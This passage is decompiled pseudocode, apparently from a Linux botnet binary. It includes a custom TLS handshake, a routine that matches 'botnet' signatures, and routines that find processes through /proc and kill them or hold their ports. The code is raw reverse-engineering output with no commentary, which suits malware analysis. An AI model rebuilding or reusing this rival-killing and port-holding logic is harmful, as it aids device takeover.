                if ((((*(short *)((int)&local_47b4 + (int)pcVar9) == 0x10) &&
                     (4 < *(ushort *)(pcVar9 + (int)&local_47b4 + 2))) &&
                    ((local_47af + 1)[(int)pcVar9] == '\x02')) &&
                   (((local_47af + 2)[(int)pcVar9] == 'h' && ((local_47af + 3)[(int)pcVar9] == '2'))
                   )) {
                  local_6c = (code *)0x1;
                }
              }
              (*(code *)PTR_memcpy_0008ffd4)(auStack_238,(int)&local_47b4 + 2,0x20);
              if (iVar7 != 0) {
                sha384_init(&local_5e0);
                sha384_update();
                sha384_update();
              }
              (*(code *)PTR_memset_0008fea8)(auStack_350,0,0x30);
              (*(code *)PTR_memset_0008fea8)(auStack_278,0,0x20);
              (*(code *)PTR_memset_0008fea8)(auStack_298,0,0x20);
              local_b8 = 0;
              local_b4 = 0;
              local_b0 = 0;
              local_ac = 0;
              local_a8 = 0;
              local_a4 = 0;
              do {
                iVar18 = (*local_60)(iVar6,&local_80,&local_47b8,local_88);
                uVar30 = local_88[0];
                if ((iVar18 < 0) || (local_80 == (code)0x15)) goto LAB_00029fb8;
              } while (local_80 != (code)0x16);
              if (iVar7 == 0) {
                pcVar21 = "kall";
                pcVar9 = local_74;
              }
              else {
                pcVar21 = "_proc_names";
                pcVar9 = (code *)(PTR_LAB_0008feb0 + 0x7290);
              }
              (*pcVar9)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_47b8,local_88[0]);
              if ((int)uVar30 < 0x10000) {
                (*(code *)PTR_memcpy_0008ffd4)(&uStack_147b8,&local_47b8,uVar30);
                pcVar9 = (code *)0x0;
                while (3 < (int)uVar30) {
                  uVar33 = (uStack_147b8 >> 0x10 & 0xff) << 0x10 | (uStack_147b8 >> 8 & 0xff) << 8 |
                           uStack_147b8 & 0xff;
                  if (uVar30 < uVar33 + 4) break;
                  if (uStack_147b8._0_1_ == '\f') {
                    if ((((0x23 < uVar33) && (cStack_147b4 == '\x03')) && (sStack_147b3 == 0x1d)) &&
                       (cStack_147b1 == ' ')) {
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_258,&uStack_147b0,0x20);
                      pcVar9 = (code *)0x1;
                    }
                  }
                  else if (uStack_147b8._0_1_ == '\x0e') {
                    if (pcVar9 == (code *)0x0) break;
                    local_70 = (code *)local_2b8;
                    secure_fill(local_70,0x20);
                    local_2b8[0] = local_2b8[0] & 0xf8;
                    local_299 = local_299 & 0x7f | 0x40;
                    local_6b0 = 0x9000000;
                    local_6ac = 0;
                    local_6a8 = 0;
                    local_6a4 = 0;
                    local_6a0 = 0;
                    local_69c = 0;
                    local_698 = 0;
                    local_694 = 0;
                    curve25519_dharith(local_70,auStack_2d8,&local_6b0);
                    curve25519_dharith(local_70,auStack_2f8,auStack_258);
                    (*(code *)PTR_memset_0008fea8)(local_70,0,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3c0,auStack_158,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3a0,auStack_238,0x20);
                    local_70 = (code *)(PTR_LAB_00090124 + -0x79f0);
                    (*local_70)(iVar7,auStack_2f8,0x20,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c90);
                    (*(code *)PTR_memset_0008fea8)(auStack_2f8,0,0x20);
                    iVar8 = local_9c;
                    iVar18 = local_a0;
                    iVar25 = local_a0 + 4;
                    if (local_9c == 0) {
                      iVar25 = local_a0 + 0xc;
                    }
                    local_68 = (code *)(iVar25 << 1);
                    (*(code *)PTR_memcpy_0008ffd4)(&local_400,auStack_238,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3e0,auStack_158,0x20);
                    (*(code *)PTR_memset_0008fea8)(auStack_4a0,0,0x60);
                    (*local_70)(iVar7,auStack_350,0x30,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7ca0);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_278,auStack_4a0,iVar18);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_298,auStack_4a0 + iVar18,iVar18);
                    local_68 = (code *)(iVar18 * 2);
                    puVar22 = auStack_4a0 + (int)local_68;
                    if (iVar8 == 0) {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_ac,puVar22,0xc);
                      (*(code *)PTR_memcpy_0008ffd4)(&local_b8,auStack_494 + (int)local_68,0xc);
                    }
                    else {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_ac,puVar22,4);
                      uVar16 = *(undefined2 *)(auStack_4a0 + (int)(local_68 + 4));
                      local_b8 = CONCAT22(uVar16,local_b8._2_2_);
                      local_b8 = CONCAT22(uVar16,*(undefined2 *)
                                                  (auStack_4a0 + 2 + (int)(local_68 + 4)));
                    }
                    local_320 = 0x10000021;
                    local_31c = 0x20;
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_31b,auStack_2d8,0x20);
                    if (iVar7 == 0) {
                      pcVar21 = "kall";
                      pcVar10 = local_74;
                    }
                    else {
                      pcVar21 = "_proc_names";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x7290);
                    }
                    (*pcVar10)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_320,0x25);
                    tls_send_record_12(iVar6,0x16,&local_320,0x25);
                    local_7c[0] = 1;
                    tls_send_record_12(iVar6,0x14,local_7c,1);
                    if (iVar7 == 0) {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
                      sha256_final(&local_6b0,auStack_380);
                    }
                    else {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,&local_5e0,0xd0);
                      sha384_final(&local_6b0,auStack_380);
                    }
                    (*local_70)(iVar7,auStack_350,0x30,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cb0);
                    local_218 = 0x1400000c;
                    local_214 = local_1b8;
                    local_210 = local_1b4;
                    local_20c = local_1b0;
                    if (iVar7 == 0) {
                      pcVar21 = "kall";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x69a8);
                    }
                    else {
                      pcVar21 = "_proc_names";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x7290);
                    }
                    (*pcVar10)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_218,0x10);
                    local_1d8 = local_ac;
                    local_94 = 0;
                    local_90 = 0;
                    if (iVar8 == 0) {
                      local_1d4 = local_a8;
                      local_1d0 = local_a4;
                      local_1f8 = 0x16030300;
                      local_1f4 = 0x10;
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_1f3,&local_94,8);
                      local_74 = (code *)&local_440;
                      cp_seal_constprop_0(auStack_278,&local_1d8,0,0);
                      local_6b0 = 0x16030300;
                      local_6ac = CONCAT13((char)local_8c,local_6ac._1_3_);
                      iVar25 = (*(code *)PTR_write_0008ffc4)(iVar6,&local_6b0,5);
                      if ((iVar25 != 5) ||
                         (pcVar10 = (code *)(*(code *)PTR_write_0008ffc4)(iVar6,local_74,local_8c),
                         pcVar10 != local_8c)) break;
                    }
                    else {
                      local_1f8 = 0x16030300;
                      local_1d4 = 0;
                      local_1d0 = 0;
                      local_1f4 = 0x10;
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_1f3,&local_94,8);
                      if (iVar18 == 0x20) {
                        uVar23 = 0x20;
                      }
                      else {
                        uVar23 = 0x10;
                      }
                      gcm_seal_key_constprop_0(auStack_278,uVar23,&local_1d8);
                      local_68 = (code *)&local_47b8;
                      local_6b0 = 0x16030300;
                      local_74 = local_8c;
                      pcVar10 = local_8c + 8;
                      local_6ac = CONCAT13((char)pcVar10,local_6ac._1_3_);
                      iVar25 = (*(code *)PTR_write_0008ffc4)(iVar6,&local_6b0,5);
                      if (iVar25 != 5) break;
                      (*(code *)PTR_memcpy_0008ffd4)(local_68 + 0x410d,local_68 + 0x4724,8);
                      (*(code *)PTR_memcpy_0008ffd4)((int)&local_6a4 + 1,&local_440,local_74);
                      pcVar31 = (code *)(*(code *)PTR_write_0008ffc4)
                                                  (iVar6,(int)&local_6ac + 1,pcVar10);
                      if (pcVar31 != pcVar10) break;
                    }
                    local_68 = (code *)local_88;
                    puVar13 = &local_47b8;
                    local_74 = (code *)&local_80;
                    pcVar10 = (code *)0x0;
                    goto LAB_0002cff4;
                  }
                  uVar30 = (uVar30 - uVar33) - 4;
                  (*(code *)PTR_memmove_00090130)
                            (&uStack_147b8,(int)&uStack_147b8 + uVar33 + 4,uVar30);
                }
              }
            }
          }
        }
      }
    }
  }
  goto LAB_00029fb8;
LAB_0002bb88:
  pcVar10 = pcVar28 + (int)pcVar32;
  if (((*(short *)((int)&local_47b4 + (int)pcVar11) == 0x10) &&
      (pcVar10 = pcVar28 + (int)pcVar32, (code *)0x2 < pcVar28)) &&
     ((pcVar10 = pcVar28 + (int)pcVar32, *(code *)((int)&local_47b4 + (int)pcVar32) == (code)0x2 &&
      (pcVar10 = pcVar28 + (int)pcVar32, local_47af[(int)pcVar11] == 'h')))) {
    if ((local_47af + 1)[(int)pcVar11] == '2') {
      local_64 = (code *)0x1;
    }
LAB_0002bb80:
    pcVar10 = pcVar28 + (int)pcVar32;
  }
  goto LAB_0002a900;
  while ((pcVar10 = pcVar9, local_80 == (code)0x14 ||
         ((pcVar10 = local_64, local_80 != (code)0x16 || (local_64 == (code *)0x0))))) {
LAB_0002cff4:
    local_64 = pcVar10;
    iVar25 = tls_recv_record(iVar6,local_74,puVar13);
    if ((iVar25 < 0) || (local_80 == (code)0x15)) goto LAB_00029fb8;
  }
  if (iVar8 == 0) {
    if (local_88[0] < 0x10) goto LAB_00029fb8;
    local_400 = local_b8;
    local_440 = 0x1603;
    local_3fc = local_b4;
    local_3f8 = local_b0;
    uVar30 = local_88[0] - 0x10 & 0xffff;
    local_43e = 3;
    local_43d = (undefined1)(uVar30 >> 8);
    local_6b0 = 0;
    local_6ac = 0;
    local_43c = (undefined1)uVar30;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_43b,&local_6b0,8);
    iVar25 = cp_open(auStack_298,&local_400,0,0);
    local_47b0 = local_47b8._0_1_;
    if (iVar25 != 0x10) goto LAB_00029fb8;
  }
  else {
    if (local_88[0] < 0x18) goto LAB_00029fb8;
    local_6ac = local_47b4;
    local_3f8 = local_47b4;
    local_440 = 0x1603;
    local_43e = 3;
    uVar30 = local_88[0] - 0x18 & 0xffff;
    local_400 = local_b8;
    local_6b0 = local_47b8;
    local_3fc = local_47b8;
    local_43d = (undefined1)(uVar30 >> 8);
    local_43c = (undefined1)uVar30;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_43b,&local_6b0,8);
    uVar23 = 0x20;
    if (iVar18 != 0x20) {
      uVar23 = 0x10;
    }
    iVar25 = gcm_open_key(auStack_298,uVar23,&local_400);
    if (iVar25 != 0x10) goto LAB_00029fb8;
    puVar13 = (undefined4 *)&local_47b0;
  }
  if ((local_47b0 == (code)0x14) && (*(char *)((int)puVar13 + 3) == '\f')) {
    if (iVar7 == 0) {
      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
      sha256_final(&local_6b0,auStack_4a0);
    }
    else {
      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,&local_5e0,0xd0);
      sha384_final(&local_6b0,auStack_4a0);
    }
    (*local_70)(iVar7,auStack_350,0x30,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cc0);
    bVar17 = 0;
    iVar7 = 0;
    do {
      pbVar24 = (byte *)((int)&local_6b0 + iVar7);
      iVar25 = iVar7 + 4;
      iVar7 = iVar7 + 1;
      bVar17 = bVar17 | *(byte *)((int)puVar13 + iVar25) ^ *pbVar24;
    } while (iVar7 != 0xc);
    if (bVar17 == 0) {
      piVar15 = (int *)malloc(0x5098);
      if (piVar15 == (int *)0x0) {
LAB_0002c090:
        (*(code *)PTR_close_0008fecc)(iVar6);
        return piVar15;
      }
      *piVar15 = iVar6;
      puVar5 = PTR_memcpy_0008ffd4;
      *(short *)(piVar15 + 1) = (short)local_78;
      *(undefined2 *)((int)piVar15 + 6) = 0x303;
      *(byte *)(piVar15 + 0x1c) = local_7e[0];
      piVar15[0x1d] = (int)local_6c;
      (*(code *)puVar5)(piVar15 + 2,auStack_278,iVar18);
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 0xd,auStack_298,iVar18);
      uVar23 = 0xc;
      if (iVar8 != 0) {
        uVar23 = 4;
      }
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 10,&local_ac,uVar23);
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 0x15,&local_b8,uVar23);
      iVar6 = 1;
LAB_0002c258:
      piVar15[0x18] = 0;
      piVar15[0x1a] = 0;
      piVar15[0x19] = iVar6;
      piVar15[0x1b] = iVar6;
      piVar15[0x1e] = 0;
      *(undefined2 *)(piVar15 + 0x1f) = 1;
      piVar15[0x20] = 0;
      piVar15[0x21] = 0;
      piVar15[0x422] = 0;
      piVar15[0x423] = 0;
      piVar15[0x1424] = 0;
      piVar15[0x1425] = 0;
      return piVar15;
    }
  }
LAB_00029fb8:
  (*(code *)PTR_close_0008fecc)(iVar6);
  return (int *)0x0;
}

// ---- tls_write @ 0002d3c0 ----

int tls_write(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  code *pcVar2;
  
  if ((param_1 == 0) || (param_3 < 1)) {
    param_3 = -1;
  }
  else {
    if (*(short *)(param_1 + 6) == 0x304) {
      pcVar2 = (code *)(PTR_LAB_00090124 + -0x6898);
    }
    else {
      pcVar2 = (code *)(PTR_LAB_00090124 + -0x6d64);
    }
    iVar1 = (*pcVar2)();
    if (iVar1 < 0) {
      param_3 = -1;
    }
  }
  return param_3;
}

// ---- tls_read_nb @ 0002d444 ----

undefined4 tls_read_nb(int *param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  undefined4 uVar2;
  pollfd local_18;
  
  uVar2 = 0xffffffff;
  if (param_1 != (int *)0x0) {
    if (0 < param_3) {
      local_18.fd = *param_1;
      local_18.events = 1;
      local_18.revents = 0;
      iVar1 = poll(&local_18,1,0);
      uVar2 = 0;
      if (0 < iVar1) {
        uVar2 = app_read(param_1,param_2,param_3);
      }
    }
    return uVar2;
  }
  return 0xffffffff;
}

// ---- tls_get_fd @ 0002d4f0 ----

undefined4 tls_get_fd(undefined4 *param_1)

{
  undefined4 uVar1;
  
  uVar1 = 0xffffffff;
  if (param_1 != (undefined4 *)0x0) {
    uVar1 = *param_1;
  }
  return uVar1;
}

// ---- tls_close @ 0002d504 ----

void tls_close(int *param_1)

{
  if (param_1 != (int *)0x0) {
    if (-1 < *param_1) {
      (*(code *)PTR_close_0008fecc)();
    }
    free(param_1);
    return;
  }
  return;
}

// ---- skip_ws @ 0002d56c ----

void skip_ws(char *param_1)

{
  for (; (*param_1 == ' ' || (*param_1 == '\t')); param_1 = param_1 + 1) {
  }
  return;
}

// ---- skip_tok @ 0002d5a0 ----

void skip_tok(void)

{
  char *pcVar1;
  uint uVar2;
  
  pcVar1 = (char *)skip_ws();
  while ((uVar2 = (int)*pcVar1 - 9, *pcVar1 != 0 &&
         ((0x17 < (uVar2 & 0xff) || ((0x800013U >> (uVar2 & 0x1f) & 1) == 0))))) {
    pcVar1 = pcVar1 + 1;
  }
  return;
}

// ---- ntk_self_pid @ 0002d614 ----

undefined4 ntk_self_pid(int param_1)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  
  iVar2 = 0;
  piVar1 = (int *)(PTR_PTR_0008ff24 + 0x7060);
  while( true ) {
    if (*(int *)(PTR_PTR_0008ff24 + 0x705c) <= iVar2) {
      return 0;
    }
    iVar3 = *piVar1;
    piVar1 = piVar1 + 1;
    if (iVar3 == param_1) break;
    iVar2 = iVar2 + 1;
  }
  return 1;
}

// ---- ntk_ring_has @ 0002d66c ----

undefined4 ntk_ring_has(int param_1)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  
  iVar2 = 0;
  piVar1 = (int *)(PTR_PTR_0008ff24 + 0x6c5c);
  while( true ) {
    if (*(int *)(PTR_PTR_0008ff24 + 0x6c58) <= iVar2) {
      return 0;
    }
    iVar3 = *piVar1;
    piVar1 = piVar1 + 1;
    if (iVar3 == param_1) break;
    iVar2 = iVar2 + 1;
  }
  return 1;
}

// ---- get_pseudo_random @ 0002d6c4 ----

uint get_pseudo_random(void)

{
  uint uVar1;
  undefined1 auStack_18 [4];
  uint local_14;
  uint local_c;
  
  (*(code *)PTR___clock_gettime64_00090134)(1,auStack_18);
  uVar1 = (*(code *)PTR_getpid_0008fed8)();
  uVar1 = local_14 ^ local_c ^ uVar1;
  uVar1 = uVar1 << 0xd ^ uVar1;
  uVar1 = uVar1 >> 0x11 ^ uVar1;
  return uVar1 << 5 ^ uVar1;
}

// ---- find_listen_inode_file @ 0002d738 ----

int find_listen_inode_file(char *param_1,uint param_2,undefined4 param_3)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  int iVar6;
  int iVar7;
  char *pcVar8;
  char *pcVar9;
  undefined4 uVar10;
  char *pcVar11;
  uint uVar12;
  byte *pbVar13;
  int iVar14;
  byte local_230 [512];
  char *local_30;
  char *local_2c;
  
  (*(code *)PTR_memcpy_0008ffd4)(local_230,PTR_DAT_0008ffd0 + -0x7768,0x11);
  bVar1 = local_230[param_2 >> 0xc];
  bVar2 = local_230[param_2 >> 8 & 0xf];
  bVar3 = local_230[param_2 & 0xf];
  bVar4 = local_230[param_2 >> 4 & 0xf];
  iVar6 = open(param_1,0);
  iVar7 = iVar6;
  if (iVar6 != -1) {
LAB_0002d80c:
    do {
      do {
        do {
          iVar7 = util_fdgets(local_230,0x1ff,iVar6);
          pbVar13 = local_230;
          if (iVar7 == 0) {
            (*(code *)PTR_close_0008fecc)(iVar6);
            return -1;
          }
          do {
            bVar5 = *pbVar13;
            if (bVar5 == 0) goto LAB_0002d80c;
            pbVar13 = pbVar13 + 1;
          } while (bVar5 != 0x3a);
          iVar7 = 0x20;
          pcVar8 = (char *)skip_ws();
          pcVar11 = pcVar8;
          do {
            pcVar9 = pcVar11;
            iVar14 = (int)*pcVar9;
            if (iVar14 == 0) goto LAB_0002d80c;
          } while ((iVar14 != iVar7) && (pcVar11 = pcVar9 + 1, iVar14 != 9));
          *pcVar9 = '\0';
          do {
            pcVar11 = pcVar8;
            if (*pcVar11 == '\0') goto LAB_0002d80c;
            pcVar8 = pcVar11 + 1;
          } while (*pcVar11 != ':');
          local_30 = pcVar11;
          local_2c = pcVar9 + 1;
          iVar7 = util_strlen();
        } while ((((iVar7 < 4) || ((byte)(local_30[1] | 0x20U) != (bVar1 | 0x20))) ||
                 ((byte)(local_30[2] | 0x20U) != (bVar2 | 0x20))) ||
                (((byte)(local_30[3] | 0x20U) != (bVar4 | 0x20) ||
                 ((byte)(local_30[4] | 0x20U) != (bVar3 | 0x20)))));
        uVar10 = skip_tok(local_2c);
        pcVar11 = (char *)skip_ws(uVar10);
      } while ((*pcVar11 != '0') || (((pcVar11[1] & 0xdfU) != 0x41 && (pcVar11[1] != 0x37))));
      iVar7 = 5;
      uVar10 = skip_tok();
      do {
        iVar7 = iVar7 + -1;
        uVar10 = skip_tok(uVar10);
      } while (iVar7 != 0);
      pcVar8 = (char *)skip_ws();
      pcVar11 = pcVar8;
      while ((uVar12 = (int)*pcVar11 - 9, *pcVar11 != 0 &&
             ((0x17 < (uVar12 & 0xff) || ((0x800013U >> (uVar12 & 0x1f) & 1) == 0))))) {
        pcVar11 = pcVar11 + 1;
      }
      *pcVar11 = '\0';
    } while ((*pcVar8 == '\0') || (*pcVar8 == '0'));
    util_strcpy(param_3);
    iVar7 = 0;
    (*(code *)PTR_close_0008fecc)(iVar6);
  }
  return iVar7;
}

// ---- is_malware_exe @ 0002da78 ----

undefined4 is_malware_exe(void)

{
  int iVar1;
  int *piVar2;
  
  piVar2 = (int *)PTR_g_botnet_sigs_0009013c;
  do {
    if (*piVar2 == 0) {
      return 0;
    }
    iVar1 = util_stristr();
    piVar2 = piVar2 + 1;
  } while (iVar1 == -1);
  return 1;
}

// ---- slurp_file @ 0002daf0 ----

int slurp_file(char *param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = open(param_1,0);
  iVar3 = 0;
  if (-1 < iVar1) {
    for (; iVar3 < param_3 + -1; iVar3 = iVar3 + iVar2) {
      iVar2 = (*(code *)PTR_read_0008ffb4)
                        (iVar1,(undefined1 *)(param_2 + iVar3),(param_3 + -1) - iVar3);
      if (iVar2 < 1) break;
    }
    (*(code *)PTR_close_0008fecc)();
    *(undefined1 *)(param_2 + iVar3) = 0;
  }
  return iVar3;
}

// ---- ntk_mention @ 0002dbac ----

bool ntk_mention(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  bool bVar2;
  undefined1 auStack_2010 [8196];
  
  iVar1 = slurp_file(param_1,auStack_2010,0x2000);
  bVar2 = false;
  if (0 < iVar1) {
    iVar1 = util_stristr(auStack_2010,iVar1,param_2);
    bVar2 = iVar1 != -1;
  }
  return bVar2;
}

// ---- nd_already_in @ 0002dc24 ----

bool nd_already_in(char *param_1,int param_2)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  byte local_4018 [16384];
  int local_18;
  
  local_18 = open(param_1,0);
  if (-1 < local_18) {
    uVar3 = (*(code *)PTR_read_0008ffb4)(local_18,local_4018,0x3fff);
    (*(code *)PTR_close_0008fecc)(local_18);
    if (0 < (int)uVar3) {
      local_4018[uVar3] = 0;
      uVar4 = (*(code *)PTR_strlen_0008ff0c)(param_2);
      uVar5 = 0xffffffff;
      if ((uVar4 != 0) && (uVar4 <= uVar3)) {
        uVar5 = 0;
        do {
          uVar7 = 0;
          do {
            bVar1 = local_4018[uVar7 + uVar5];
            iVar8 = (int)(char)bVar1;
            bVar2 = *(byte *)(param_2 + uVar7);
            iVar6 = (int)(char)bVar2;
            if (bVar1 - 0x41 < 0x1a) {
              iVar8 = (int)((bVar1 + 0x20) * 0x1000000) >> 0x18;
            }
            if (bVar2 - 0x41 < 0x1a) {
              iVar6 = (int)((bVar2 + 0x20) * 0x1000000) >> 0x18;
            }
          } while ((iVar8 == iVar6) && (uVar7 = uVar7 + 1, uVar7 < uVar4));
          if (uVar4 == uVar7) goto LAB_0002dd68;
          uVar5 = uVar5 + 1;
        } while (uVar5 <= uVar3 - uVar4);
        uVar5 = 0xffffffff;
      }
LAB_0002dd68:
      return uVar5 != 0xffffffff;
    }
  }
  return false;
}

// ---- read_ppid @ 0002dd74 ----

undefined4 read_ppid(undefined4 param_1)

{
  char cVar1;
  int iVar2;
  undefined4 uVar3;
  char *pcVar4;
  char *pcVar5;
  undefined *puVar6;
  char acStack_1218 [4096];
  char local_218 [512];
  int local_18;
  
  iVar2 = util_strcpy(acStack_1218,PTR_DAT_0008ffd0 + -0x7754);
  pcVar5 = acStack_1218 + iVar2;
  iVar2 = util_strcpy(pcVar5,param_1);
  util_strcpy(pcVar5 + iVar2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ccc);
  local_18 = open(acStack_1218,0);
  pcVar5 = local_218;
  if (-1 < local_18) {
    iVar2 = (*(code *)PTR_read_0008ffb4)(local_18,pcVar5,0x1ff);
    (*(code *)PTR_close_0008fecc)(local_18);
    if (0 < iVar2) {
      local_218[iVar2] = '\0';
      puVar6 = PTR_DAT_0008ffd0 + -0x774c;
      while (*pcVar5 != '\0') {
        iVar2 = util_strncmp(pcVar5,puVar6,5);
        pcVar4 = pcVar5 + 5;
        if (iVar2 != 0) {
          for (; (*pcVar4 == ' ' || (*pcVar4 == '\t')); pcVar4 = pcVar4 + 1) {
          }
          uVar3 = (*(code *)PTR_atoi_0008ff8c)();
          return uVar3;
        }
        do {
          cVar1 = *pcVar5;
          if (cVar1 == '\0') {
            return 0;
          }
          pcVar5 = pcVar5 + 1;
        } while (cVar1 != '\n');
      }
    }
  }
  return 0;
}

// ---- kill_inode_owner @ 0002df00 ----

void kill_inode_owner(undefined4 param_1,int param_2)

{
  undefined *puVar1;
  int iVar2;
  DIR *__dirp;
  dirent64 *pdVar3;
  int iVar4;
  DIR *__dirp_00;
  undefined1 *puVar5;
  char *pcVar6;
  char *pcVar7;
  undefined1 auStack_5078 [4096];
  undefined1 auStack_4078 [4096];
  undefined1 auStack_3078 [4096];
  undefined1 auStack_2078 [4096];
  char acStack_1078 [4096];
  undefined1 auStack_78 [64];
  int local_38;
  code *local_34;
  undefined *local_30;
  dirent64 *local_2c;
  
  local_38 = (*(code *)PTR_getppid_00090140)();
  iVar2 = util_strcpy(auStack_78,PTR_DAT_0008ffd0 + -0x7744);
  puVar5 = auStack_78 + iVar2;
  iVar2 = util_strcpy(puVar5,param_1);
  puVar5[iVar2] = 0x5d;
  (puVar5 + iVar2)[1] = 0;
  __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  puVar1 = PTR_DAT_0008ffd0;
  if (__dirp != (DIR *)0x0) {
    local_34 = (code *)(PTR_LAB_00090124 + -0x228c);
    local_30 = PTR_DAT_0008ffd0 + -0x7754;
LAB_0002dfcc:
    pdVar3 = readdir64(__dirp);
    if (pdVar3 != (dirent64 *)0x0) {
      pcVar6 = pdVar3->d_name;
      if (((((byte)(pdVar3->d_name[0] - 0x31U) < 9) &&
           (iVar2 = (*(code *)PTR_atoi_0008ff8c)(pcVar6), iVar2 != 1)) && (iVar2 != param_2)) &&
         ((iVar4 = (*local_34)(pcVar6), param_2 != iVar4 && (local_38 != iVar4)))) {
        iVar4 = util_strcpy(auStack_4078,puVar1 + -0x7754);
        puVar5 = auStack_4078 + iVar4;
        iVar4 = util_strcpy(puVar5,pcVar6);
        util_strcpy(puVar5 + iVar4,PTR_DAT_0008ffd0 + -0x7094);
        iVar4 = (*(code *)PTR_readlink_0008ff90)(auStack_4078,auStack_5078,0xfff);
        if (0 < iVar4) {
          auStack_5078[iVar4] = 0;
          iVar4 = util_stristr(auStack_5078,iVar4,
                               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f0);
          if ((iVar4 != -1) ||
             ((0 < *(int *)(PTR_DAT_00090148 + -0x4c6c) &&
              (iVar4 = util_strcmp(auStack_5078,PTR_DAT_00090148 + -0x4c68), iVar4 != 0))))
          goto LAB_0002dfcc;
        }
        iVar4 = util_strcpy(acStack_1078,local_30);
        pcVar7 = acStack_1078 + iVar4;
        iVar4 = util_strcpy(pcVar7,pcVar6);
        util_strcpy(pcVar7 + iVar4,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2908);
        __dirp_00 = opendir(acStack_1078);
        if (__dirp_00 != (DIR *)0x0) {
          do {
            do {
              do {
                pdVar3 = readdir64(__dirp_00);
                if (pdVar3 == (dirent64 *)0x0) goto LAB_0002e248;
                local_2c = pdVar3;
              } while (pdVar3->d_name[0] == '.');
              iVar4 = util_strcpy(auStack_2078,acStack_1078);
              auStack_2078[iVar4] = 0x2f;
              util_strcpy(auStack_2078 + iVar4 + 1,local_2c->d_name);
              iVar4 = (*(code *)PTR_readlink_0008ff90)(auStack_2078,auStack_3078,0xfff);
            } while (iVar4 < 1);
            auStack_3078[iVar4] = 0;
            iVar4 = util_strcmp(auStack_3078,auStack_78);
          } while (iVar4 == 0);
          kill(iVar2,9);
LAB_0002e248:
          closedir(__dirp_00);
        }
      }
      goto LAB_0002dfcc;
    }
    closedir(__dirp);
  }
  return;
}

// ---- kill_process_tree @ 0002e2d0 ----

void kill_process_tree(int param_1)

{
  DIR *__dirp;
  dirent64 *pdVar1;
  int iVar2;
  int iVar3;
  
  __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  if (__dirp == (DIR *)0x0) {
    return;
  }
  while (pdVar1 = readdir64(__dirp), pdVar1 != (dirent64 *)0x0) {
    if (((((byte)(pdVar1->d_name[0] - 0x30U) < 10) && (iVar2 = read_ppid(), iVar2 == param_1)) &&
        (iVar2 = (*(code *)PTR_atoi_0008ff8c)(pdVar1->d_name), 1 < iVar2)) &&
       ((iVar3 = (*(code *)PTR_getpid_0008fed8)(), iVar3 != iVar2 &&
        (iVar3 = (*(code *)PTR_getppid_00090140)(), iVar3 != iVar2)))) {
      kill(iVar2,9);
    }
  }
  closedir(__dirp);
  return;
}

// ---- bind_hold_udp @ 0002e42c ----

void bind_hold_udp(int param_1,uint16_t param_2)

{
  int __fd;
  socklen_t __len;
  sockaddr local_40;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20 [2];
  
  __fd = socket(param_1,1,0);
  if (-1 < __fd) {
    local_20[0] = 1;
    setsockopt(__fd,0xffff,4,local_20,4);
    if (param_1 == 10) {
      local_24 = 0;
      setsockopt(__fd,0x29,0x1a,&local_24,4);
      local_40.sa_data[2] = '\0';
      local_40.sa_data[3] = '\0';
      local_40.sa_data[4] = '\0';
      local_40.sa_data[5] = '\0';
      local_40.sa_data[6] = '\0';
      local_40.sa_data[7] = '\0';
      local_40.sa_data[8] = '\0';
      local_40.sa_data[9] = '\0';
      local_40.sa_data[10] = '\0';
      local_40.sa_data[0xb] = '\0';
      local_40.sa_data[0xc] = '\0';
      local_40.sa_data[0xd] = '\0';
      local_30 = 0;
      local_2c = 0;
      local_28 = 0;
      local_40.sa_data[0] = '\0';
      local_40.sa_data[1] = '\0';
      local_40.sa_family = 10;
      local_40.sa_data._0_2_ = htons(param_2);
      __len = 0x1c;
    }
    else {
      local_40.sa_data[2] = '\0';
      local_40.sa_data[3] = '\0';
      local_40.sa_data[4] = '\0';
      local_40.sa_data[5] = '\0';
      local_40.sa_data[6] = '\0';
